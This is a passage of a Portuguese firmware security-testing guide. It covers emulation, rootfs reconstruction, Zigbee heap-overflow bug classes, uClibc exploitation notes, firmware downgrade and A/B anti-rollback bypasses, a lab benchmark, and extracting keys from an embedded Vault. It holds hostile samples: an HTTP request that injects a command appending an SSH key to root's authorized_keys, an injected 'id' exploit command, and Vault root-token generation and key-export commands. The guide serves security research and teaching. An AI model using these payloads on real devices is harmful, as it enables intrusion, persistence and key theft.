Ferramentas como [Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) e outras facilitam a emulação completa de firmware, automatizando o processo e auxiliando na análise dinâmica.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Reconstrução de sistemas de arquivos raiz divididos e verificados para emulação

Se o superbloco do SquashFS puder ser lido, mas os deslocamentos do inode, do diretório ou da tabela de fragmentos forem impossíveis, não aplique imediatamente um patch ao `unsquashfs`. Faça engenharia reversa do binário de inicialização inicial e reproduza o grafo de dispositivos de bloco que ele cria: sistemas embarcados podem expor uma partição raiz nominal, mas construir o sistema de arquivos real com um mapeamento `dm-linear` que acrescenta setores emprestados de outra partição. Verificações limitadas ao superbloco podem ser bem-sucedidas mesmo quando todos os blocos de metadados posteriores estão deslocados.<sup>[[11]](#references)</sup>

Preserve exatamente a aritmética do firmware. Em particular, identifique se os comprimentos estão em bytes, setores de 512 bytes ou páginas de 4 KiB; reproduza os deslocamentos e truncamentos na ordem original; e considere as regiões finais dependentes do banco em layouts A/B. Por exemplo, `(partition_bytes >> 12) << 3` primeiro trunca para um limite de 4 KiB e só então expressa o resultado em setores de 512 bytes; substituí-lo por `partition_bytes // 512` pode deslocar a extensão anexada em alguns quilobytes e corromper todas as tabelas SquashFS subsequentes.<sup>[[11]](#references)</sup>

Um fluxo de trabalho útil para validação é:<sup>[[11]](#references)</sup>

1. Recupere do binário do verificador/init o dispositivo de origem, o setor inicial e o comprimento de cada segmento `dm-linear`.
2. Concatene ou mapeie as extensões sem alterar a semântica de alinhamento.
3. Se a extração ainda falhar, pesquise apenas uma pequena janela em torno do limite previsto e exija várias estruturas de metadados válidas consecutivas, em vez de aceitar apenas um superbloco plausível.
4. Execute um `unsquashfs` sem modificações na imagem reconstruída; percorrer com sucesso todos os diretórios e fragmentos é uma evidência mais forte do que `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Substituição do dm-verity controlada pelo analista

Quando o analista controla o kernel QEMU, o initramfs e os discos virtuais, é possível inicializar uma raiz modificada substituindo o PID 1 de verificação do fornecedor por um pequeno init vinculado estaticamente. Esta é uma **substituição da cadeia de inicialização em laboratório**, não uma quebra do dm-verity, da assinatura RSA, do Secure Boot nem de uma chave selada por TPM.<sup>[[11]](#references)</sup>

O init substituto deve espelhar as partes operacionais do caminho de inicialização original: montar `devtmpfs`, chamar `setsid()`, conectar `/dev/console` aos descritores de arquivo 0–2, montar `/proc` e `/sys`, aguardar o dispositivo de bloco fornecido, montar a raiz editada como somente leitura, desmontar os pseudo sistemas de arquivos da raiz antiga, mover a nova montagem para `/`, executar `chroot` e `execve()` o `/sbin/init` original do firmware. Desmontar `/dev`, `/proc` e `/sys` **antes** de `MS_MOVE` evita desmontar acidentalmente pontos de montagem pertencentes à nova raiz.<sup>[[11]](#references)</sup>

Mantenha o estado mutável do dispositivo separado da raiz imutável modificada. Uma sobreposição qcow2 pode preservar o estado LVM do disco original enquanto um segundo disco virtio somente leitura fornece o SquashFS editado:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Depuração do estado da imagem offline

Inspecione o estado persistente fora do sistema convidado quando inicializações lentas, scripts de inicialização destrutivos ou registros de console não confiáveis dificultarem a identificação da falha. Nunca conecte uma sobreposição que esteja sendo usada por uma VM em execução; exponha-a com `qemu-nbd`, restrinja a descoberta do LVM à partição NBD pretendida e desative o grupo de volumes antes de desconectá-lo.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Para um isolamento de falhas reproduzível, grave arquivos de marcador com carimbo de data e hora em um volume gravável estável e verifique-os offline; `/dev/kmsg`, FIFOs e consoles transitórios podem gerar falsos negativos devido à limitação de taxa ou ao encerramento prematuro de processos. Compare também as interfaces exatas entre camadas antes de alterar código não relacionado: `uname -r` versus `/lib/modules/`, recursos ext4 no disco versus configuração do kernel e geração de `libGL` do Mesa versus ABI do driver DRI e nomes de drivers derivados de PCI. Um componente pode existir e até mesmo ser carregado com sucesso por `dlopen()`, mas continuar inutilizável porque o consumidor espera uma ABI diferente.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Análise dinâmica na prática

Nesta etapa, usa-se um ambiente de dispositivo real ou emulado para análise. É essencial manter o acesso ao shell do sistema operacional e ao sistema de arquivos. A emulação pode não reproduzir perfeitamente as interações com o hardware, exigindo reinicializações ocasionais da emulação. A análise deve revisitar o sistema de arquivos, explorar páginas da Web e serviços de rede expostos e investigar vulnerabilidades do carregador de inicialização. Os testes de integridade do firmware são fundamentais para identificar possíveis vulnerabilidades de backdoor.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Técnicas de análise em tempo de execução

A análise em tempo de execução envolve interagir com um processo ou binário no ambiente operacional, usando ferramentas como gdb-multiarch, Frida e Ghidra para definir pontos de interrupção e identificar vulnerabilidades por meio de fuzzing e outras técnicas.

Para alvos embarcados sem um depurador completo, **copie um `gdbserver` vinculado estaticamente** para o dispositivo e conecte-se a ele remotamente:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Mapeamento de mensagens Zigbee / coprocessador de rádio

Em hubs de IoT, a pilha de RF costuma ser dividida entre um **MCU de rádio** e um processo em espaço de usuário do Linux. Um fluxo de trabalho útil é mapear o caminho:<sup>[[8]](#references)</sup>

1. **Quadro de RF** transmitido pelo ar
2. **Analisador do lado do controlador** no MCU de rádio
3. **Protocolo de texto serial/UART ou TLV** encaminhado ao Linux (por exemplo, `/dev/tty*`)
4. **Despachante da aplicação** no daemon principal
5. **Manipulador específico do protocolo / máquina de estados**

Essa arquitetura cria dois alvos de engenharia reversa em vez de um. Se o controlador converter quadros de rádio binários em um protocolo textual como `Group,Command,arg1,arg2,...`, recupere:

- Os **grupos de mensagens** e as tabelas de despacho
- Quais mensagens podem vir da **rede** e quais podem vir do próprio controlador
- Os campos exatos de **identificação específicos do fabricante** (por exemplo, `manufacturer_code` e `cluster_command` do Zigbee)
- Quais manipuladores só podem ser acessados durante as fases de **comissionamento**, descoberta ou download de firmware/modelo

Especificamente para Zigbee, capture o tráfego de pareamento e verifique se o alvo ainda depende da **chave de enlace** padrão `ZigBeeAlliance09`. Nesse caso, a captura do tráfego de comissionamento pode revelar a **chave de rede**. Os códigos de instalação do Zigbee 3.0 reduzem essa exposição; portanto, observe se o dispositivo testado realmente os exige.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Manipuladores de protocolo específicos do fabricante e acessibilidade condicionada pela FSM

Os comandos Zigbee/ZCL específicos do fabricante costumam ser alvos melhores do que os clusters padronizados, pois alimentam **código de análise personalizado** e **FSMs** internas com validação menos testada em campo.<sup>[[8]](#references)</sup>

Fluxo de trabalho prático:

- Faça engenharia reversa do despachante de comandos até encontrar o **manipulador exclusivo do fabricante**.
- Recupere as tabelas de **estado da FSM**, **evento**, **verificação**, **ação** e **próximo estado** .
- Identifique **estados de transição** que avançam automaticamente e ramificações de nova tentativa/erro que acabam redefinindo ou liberando o estado controlado pelo invasor.
- Confirme quais trocas legítimas do protocolo são necessárias para colocar o daemon no estado vulnerável, em vez de presumir que o manipulador com erro está sempre acessível.

Em protocolos sensíveis ao tempo, a reprodução de pacotes a partir de uma estrutura Python pode ser lenta demais. Uma abordagem mais confiável é emular um dispositivo legítimo em hardware real (por exemplo, um **nRF52840**) com uma pilha de nível profissional do fabricante, para expor os **endpoints**, **atributos** e tempos de comissionamento corretos.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Classe de bugs de downloads fragmentados em daemons incorporados

Uma classe recorrente de bugs de firmware aparece em **downloads fragmentados de blobs/modelos/configurações**:<sup>[[8]](#references)</sup>

1. O **primeiro fragmento** (`offset == 0`) armazena `ctx->total_size` e aloca `malloc(total_size)`.
2. Os fragmentos posteriores validam apenas os campos **locais ao pacote** controlados pelo invasor, como `packet_total_size >= offset + chunk_len`.
3. A cópia usa `memcpy(&ctx->buffer[offset], chunk, chunk_len)` sem verificar se o valor está dentro do **tamanho alocado originalmente**.

Isso permite que um invasor envie:

- Um primeiro fragmento válido com um tamanho total declarado **pequeno** para forçar uma pequena alocação no heap.
- Um fragmento posterior com o **deslocamento esperado** , mas um `chunk_len` maior.
- Um tamanho local ao pacote falsificado que passa pelas verificações recentes, mas ainda causa um estouro do buffer alocado originalmente.

Quando o caminho vulnerável está por trás da lógica de comissionamento, a exploração precisa incluir **emulação de dispositivo** suficiente para conduzir o alvo ao estado esperado de download de modelo ou de blob antes de enviar os fragmentos malformados.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Acionadores de `free()` orientados pelo protocolo

Em daemons incorporados, a maneira mais fácil de acionar a exploração de metadados do heap muitas vezes não é "esperar pela limpeza", mas **forçar o próprio tratamento de erros do protocolo**:<sup>[[8]](#references)</sup>

- Envie fragmentos subsequentes malformados para levar a FSM aos estados de **nova tentativa** ou **erro** .
- Exceda o limite de tentativas para que o daemon **reinicialize o contexto** e libere o buffer corrompido.
- Use esse `free()` previsível para acionar primitivas do alocador antes que o processo falhe por motivos não relacionados.

Isso é especialmente útil contra alocadores do tipo **musl/uClibc/dlmalloc** no Linux incorporado, onde corromper os metadados de chunks pode transformar a lógica de unlink/unbin em uma primitiva de escrita. Um padrão estável consiste em corromper um **campo de tamanho** para redirecionar a travessia do alocador a **chunks falsos preparados dentro do buffer excedido**, em vez de sobrescrever imediatamente ponteiros reais de bin e causar a falha do processo.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Exploração de binários e prova de conceito

Desenvolver uma PoC para vulnerabilidades identificadas exige um conhecimento profundo da arquitetura alvo e programação em linguagens de baixo nível. Proteções de tempo de execução de binários são raras em sistemas incorporados, mas, quando presentes, técnicas como programação orientada a retorno (ROP) podem ser necessárias.

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Notas sobre exploração de fastbin do uClibc (Linux incorporado)

- **Fastbins + consolidação:** o uClibc usa fastbins semelhantes aos do glibc. Uma alocação grande posterior pode acionar `__malloc_consolidate()`, portanto, qualquer chunk falso precisa passar pelas verificações (tamanho plausível, `fd = 0` e chunks ao redor considerados "em uso").<sup>[[6]](#references)</sup>
- **Binaries não PIE sob ASLR:** se o ASLR estiver ativado, mas o binário principal não for **PIE**, os endereços de `.data/.bss` dentro do binário são estáveis. É possível direcionar uma região que já se assemelhe a um cabeçalho válido de chunk do heap para fazer uma alocação fastbin apontar para uma **tabela de ponteiros de função**.
- **NUL que interrompe o parser:** ao analisar JSON, um `\x00` no payload pode interromper a análise, mantendo os bytes finais controlados pelo atacante para um pivô de pilha/uma cadeia ROP.
- **Shellcode via `/proc/self/mem`:** uma cadeia ROP que chama `open("/proc/self/mem")`, `lseek()` e `write()` pode gravar shellcode executável em um mapeamento conhecido e saltar até ele.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Sistemas operacionais preparados para análise de firmware

Sistemas operacionais como [AttifyOS](https://github.com/adi0x90/attifyos) e [EmbedOS](https://github.com/scriptingxss/EmbedOS) oferecem ambientes pré-configurados para testes de segurança de firmware, equipados com as ferramentas necessárias.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Sistemas operacionais preparados para analisar firmware

- [**AttifyOS**](https://github.com/adi0x90/attifyos): o AttifyOS é uma distribuição criada para ajudar você a realizar avaliações de segurança e testes de penetração em dispositivos da Internet das Coisas (IoT). Ele economiza muito tempo ao oferecer um ambiente pré-configurado com todas as ferramentas necessárias instaladas.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): sistema operacional para testes de segurança em dispositivos embarcados, baseado no Ubuntu 18.04 e pré-carregado com ferramentas para testes de segurança de firmware.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Ataques de downgrade de firmware e mecanismos de atualização inseguros

Mesmo quando um fornecedor implementa verificações de assinatura criptográfica para imagens de firmware, **a proteção contra reversão de versão (downgrade) costuma ser omitida**. Quando o carregador de inicialização ou de recuperação verifica apenas a assinatura com uma chave pública incorporada, mas não compara a *versão* (ou um contador monotônico) da imagem que está sendo gravada, um atacante pode instalar legitimamente um **firmware mais antigo e vulnerável, que ainda tem uma assinatura válida** , reintroduzindo assim vulnerabilidades já corrigidas.<sup>[[4]](#references)</sup>

Fluxo de ataque típico:

1. **Obter uma imagem antiga assinada**
   * Obtê-la no portal público de downloads, na CDN ou no site de suporte do fornecedor.
   * Extraí-la de aplicativos móveis/de desktop complementares (por exemplo, dentro de um APK do Android, em `assets/firmware/`).
   * Obtê-la em repositórios de terceiros, como VirusTotal, arquivos da Internet, fóruns etc.
2. **Carregar ou disponibilizar a imagem para o dispositivo** por qualquer canal de atualização exposto:
   * Interface web, API do aplicativo móvel, USB, TFTP, MQTT etc.
   * Muitos dispositivos IoT para o consumidor expõem endpoints HTTP(S) *sem autenticação* que aceitam blobs de firmware codificados em Base64, decodificam-nos no servidor e acionam a recuperação/atualização.
3. Após o downgrade, explorar uma vulnerabilidade corrigida em uma versão mais recente (por exemplo, um filtro contra injeção de comandos que foi adicionado posteriormente).
4. Opcionalmente, reinstalar a imagem mais recente ou desativar as atualizações para evitar a detecção após obter persistência.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Exemplo: injeção de comandos após downgrade

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

No firmware vulnerável (com downgrade), o parâmetro `md5` é concatenado diretamente a um comando de shell sem sanitização, permitindo a injeção de comandos arbitrários (neste caso, habilitando o acesso root por chave SSH). Versões posteriores do firmware introduziram um filtro básico de caracteres, mas a ausência de proteção contra downgrade torna a correção inútil.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Extração de firmware de aplicativos móveis

Muitos fornecedores incluem imagens completas de firmware nos aplicativos móveis complementares para que o aplicativo possa atualizar o dispositivo por Bluetooth/Wi-Fi. Esses pacotes geralmente são armazenados sem criptografia no APK/APEX em caminhos como `assets/fw/` ou `res/raw/`. Ferramentas como `apktool`, `ghidra` ou até mesmo o simples `unzip` permitem extrair imagens assinadas sem tocar no hardware físico.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Contorno da proteção contra rollback apenas no atualizador em projetos com slots A/B

Alguns fornecedores implementam, de fato, uma **trava** contra downgrade, mas apenas na lógica do *atualizador* (por exemplo, uma rotina UDS via CAN, um comando de recuperação ou um agente OTA em espaço de usuário). Se o **bootloader** verificar posteriormente apenas a assinatura/CRC da imagem e confiar na tabela de partições ou nos metadados do slot, ainda será possível contornar a proteção contra rollback.<sup>[[7]](#references)</sup>

Projeto frágil típico:

- Os metadados do firmware contêm um descritor de versão e uma **trava de segurança** / um contador monotônico.
- O atualizador compara a trava da imagem com um valor armazenado no armazenamento persistente e rejeita imagens assinadas mais antigas.
- O bootloader **não** analisa essa trava e apenas verifica o cabeçalho, o CRC e a assinatura antes de inicializar o slot selecionado.
- A ativação do slot é armazenada separadamente em uma tabela de partições ou em um contador de geração por slot e **não está vinculada criptograficamente** ao resumo exato do firmware que foi validado.

Isso cria uma primitiva de **validar uma imagem / inicializar outra** em sistemas com dois slots. Se o invasor conseguir fazer com que o atualizador marque o slot B como o próximo destino de inicialização usando uma imagem atual assinada e, depois, conseguir sobrescrever o slot B antes da reinicialização, o bootloader ainda poderá inicializar a imagem com downgrade, pois confia apenas nos metadados do slot já confirmados.

Padrão comum de exploração:

1. Carregue um firmware **atual e assinado** no slot passivo e execute a rotina normal de validação/troca para que o layout marque esse slot como o próximo ativo.
2. **Não reinicialize ainda**. Entre novamente na rotina de preparação/apagamento do slot na mesma sessão.
3. Explore a lógica obsoleta de estado de inicialização ou de seleção de slot para que o atualizador apague o **mesmo slot físico** que acabou de ser promovido.
4. Grave nesse slot um firmware **mais antigo, mas ainda assinado** .
5. Ignore a rotina de validação que aplica a trava e reinicialize diretamente.
6. O bootloader seleciona o slot promovido, verifica apenas a assinatura/integridade e inicializa a imagem antiga.

O que procurar ao fazer engenharia reversa de implementações de atualização A/B:

- Seleção de slot derivada de **sinalizadores de inicialização** que não são atualizados após uma troca bem-sucedida.
- Uma rotina no estilo `prepare_passive_slot()` que apaga um slot com base em um estado obsoleto, em vez do **layout atualmente confirmado**.
- Uma função no estilo `part_write_layout()` que apenas incrementa um **contador de geração** / sinalizador de ativo e não armazena o hash validado da imagem.
- Verificações de ratchet implementadas em código de espaço de usuário ou no código do atualizador, mas **não** nos estágios de ROM / bootloader / inicialização segura.
- Rotinas de apagamento ou recuperação que deixam o slot marcado como inicializável mesmo depois que seu conteúdo foi removido e regravado.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Lista de verificação para avaliar a lógica de atualização

* O transporte/autenticação do *endpoint de atualização* está adequadamente protegido (TLS + autenticação)?
* O dispositivo compara **números de versão** ou um **contador monotônico anti-rollback** antes de gravar a imagem?
* A imagem é verificada dentro de uma cadeia de inicialização segura (por exemplo, assinaturas verificadas pelo código da ROM)?
* O **bootloader aplica o mesmo ratchet** que o atualizador, em vez de apenas verificar a assinatura/CRC?
* Os metadados de ativação do slot estão **vinculados ao resumo criptográfico/à versão do firmware validado** ou o slot pode ser modificado após a promoção?
* Após uma troca de slot bem-sucedida, o dispositivo é forçado a reiniciar ou as rotinas posteriores de atualização/remoção continuam acessíveis na mesma sessão?
* O código do espaço de usuário realiza verificações adicionais de integridade (por exemplo, mapa de partições permitido, número do modelo)?
* Os fluxos de atualização *parcial* ou de *backup* reutilizam a mesma lógica de validação?

> 💡  Se algum dos itens acima estiver faltando, provavelmente a plataforma está vulnerável a ataques de rollback.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Firmware vulnerável para praticar

Para praticar a descoberta de vulnerabilidades em firmware, use os seguintes projetos de firmware vulnerável como ponto de partida.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- O Projeto de Firmware para Roteador Extremamente Vulnerável
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Roteador ARM Muito Vulnerável (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Máquina virtual da Azeria Labs 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Dispositivo IoT Extremamente Vulnerável (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Compare uma imagem IoT vulnerável com sua versão corrigida

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) fornece imagens sintéticas do Yocto `qemuarm64` com um perfil de dispositivo e uma vulnerabilidade por imagem, além de versões corrigidas para comparação.<sup>[[16]](#references)</sup> Estas são imagens de laboratório, **não são firmware de fornecedores**: alguns casos derivados de rádio transportam quadros de aplicação por MQTT ou TCP, em vez de emular o rádio.<sup>[[17]](#references)</sup> Execute-as apenas em um ambiente isolado e descartável; não exponha portas encaminhadas a redes não confiáveis.<sup>[[16]](#references)</sup>

Para testar uma exploração por regressão, crie uma imagem e sua equivalente `-fixed`, inicialize-as **uma de cada vez**, e envie a mesma entrada para cada uma.<sup>[[17]](#references)[[18]](#references)</sup> A equivalente corrigida mantém o dispositivo e o serviço, mas remove a vulnerabilidade visada.<sup>[[18]](#references)</sup> `--only-fixed` seleciona apenas imagens corrigidas, e `--firmware` limita a compilação a um ID exato.<sup>[[19]](#references)</sup> O Docker Compose compila a imagem Yocto; para inicializar no host, são necessários o QEMU e o `zstd`, ou `scripts/run-qemu-docker.sh` em um host Linux com Docker.<sup>[[16]](#references)</sup>

Por exemplo, na raiz do repositório de benchmark, compare o caso de [injeção de comandos](../../pentesting-web/command-injection.md) na manutenção MQTT da tomada inteligente.<sup>[[17]](#references)</sup> Inicialize a imagem vulnerável em um terminal, e execute o cliente em outro; pare o QEMU antes de inicializar a imagem corrigida e repita a mesma solicitação do cliente.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> O cliente usa a porta MQTT `1883` encaminhada para o host; a resposta vulnerável inclui `uid=0(root)`, enquanto a imagem corrigida não deve executar o `id` injetado.<sup>[[17]](#references)[[18]](#references)</sup> Isso testa o sinal da exploração, não apenas uma descoberta estática.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Para outros IDs de imagem e clientes de teste específicos de protocolo, consulte o guia de payloads de dispositivos do benchmark. O caso de PLC sintético encaminha a porta Modbus/TCP `502` do convidado para a porta `1502` do host; as páginas de [Modbus](../../network-services-pentesting/pentesting-modbus.md) e [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) abordam os protocolos subjacentes.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Recuperação de chaves de descriptografia de firmware a partir do estado de KMS/Vault incorporado

Quando uma imagem de atualização combina metadados pequenos em texto simples com um grande bloco de alta entropia, faça a triagem do contêiner antes de tentar qualquer força bruta:<sup>[[1]](#references)</sup>

- Despeje cabeçalhos, deslocamentos e limites de linha com `hexdump`, `xxd`, `strings -tx`, `base64 -d` e `binwalk -E`.
- `Salted__` geralmente indica o formato `enc` do OpenSSL: os 8 bytes seguintes são o salt e os bytes restantes são o texto cifrado.
- Um campo Base64 que, ao ser decodificado, resulta em exatamente `256` bytes é um forte indício de que você está diante de um texto cifrado RSA-2048 que encapsula uma senha/chave de sessão aleatória do firmware.
- Material PGP destacado no mesmo arquivo costuma proteger apenas a autenticidade; não presuma que seja o mecanismo de confidencialidade.

Se a busca estática por chaves (`grep`, `strings`, buscas por PEM/PGP) não funcionar, faça engenharia reversa do **fluxo operacional de descriptografia** , em vez de apenas procurar chaves privadas:

- Descompile o binário do atualizador/gerenciamento e rastreie quem lê o blob criptografado, qual auxiliar/API o desembrulha e qual nome lógico de chave ele solicita.
- Procure no sistema de arquivos raiz extraído o estado do KMS (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`), além de arquivos de unidade e scripts de inicialização.
- Trate comandos em texto simples como `vault operator unseal ...`, chaves de recuperação, tokens de bootstrap ou scripts locais de desbloqueio automático do KMS como equivalentes a material de chave privada.

Se o appliance incluir o binário original do Vault e o backend de armazenamento, reproduzir esse ambiente geralmente é mais fácil do que reimplementar os componentes internos do Vault:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Com acesso root ao KMS clonado:

- Torne as chaves de trânsito exportáveis somente dentro do clone isolado: `vault write transit/keys/<name>/config exportable=true`
- Exporte a chave de desembrulhamento: `vault read transit/export/encryption-key/<name>`
- Teste a chave RSA recuperada com o par exato de preenchimento/hash usado pelo KMS. Uma tentativa malsucedida de descriptografia PKCS#1 v1.5 e uma tentativa malsucedida de descriptografia OAEP padrão **não** provam que a chave está errada; muitos fluxos baseados no Vault usam OAEP com SHA-256, enquanto bibliotecas comuns usam SHA-1 por padrão.
- Se o payload começar com `Salted__`, reproduza exatamente a KDF OpenSSL do fornecedor (`EVP_BytesToKey`, geralmente MD5 em appliances antigos) antes de tentar a descriptografia AES-CBC.

Isso transforma o "firmware criptografado" em um problema mais geral: **recuperar as chaves operacionais do appliance e, em seguida, reproduzir offline os parâmetros exatos de desembrulhamento + KDF**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Treinamentos e certificações

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Quebrando firmware com Claude: competência de nível sênior, autonomia de nível júnior](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Metodologia de testes de segurança de firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Hacking prático de IoT: o guia definitivo para atacar a Internet das Coisas](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Explorando vulnerabilidades zero-day em hardware abandonado – blog da Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Como um dispositivo inteligente de US$ 20 me deu acesso à sua casa](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Agora você vê mi: agora está comprometido](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - Explorando o Tesla Wall Connector pelo conector da porta de carregamento - Parte 2: contornando a proteção contra downgrade](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Faça piscar: exploração via OTA do Philips Hue Bridge](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS no QEMU Parte 1: Descompactação](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Documentação do kernel Linux - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS no QEMU Parte 2: Depuração e correção](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Senhas do BIOS da Dell: criptografia XOR fraca permite recuperação da memória flash SPI (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Ferramenta para recuperar senhas do BIOS da Dell](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Aprimorando habilidades em hacking de hardware, parte 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Como e por que hackeamos a carteira de hardware Cypherock: a história completa](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [README do IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [Cenários de dispositivos nativos e cargas úteis do IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [Guia do IoTPwnBench para twins corrigidos e compilação de firmware](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [Script de seleção de compilação do IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Modificando o My Arcade Contra Pocket Player — Parte II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
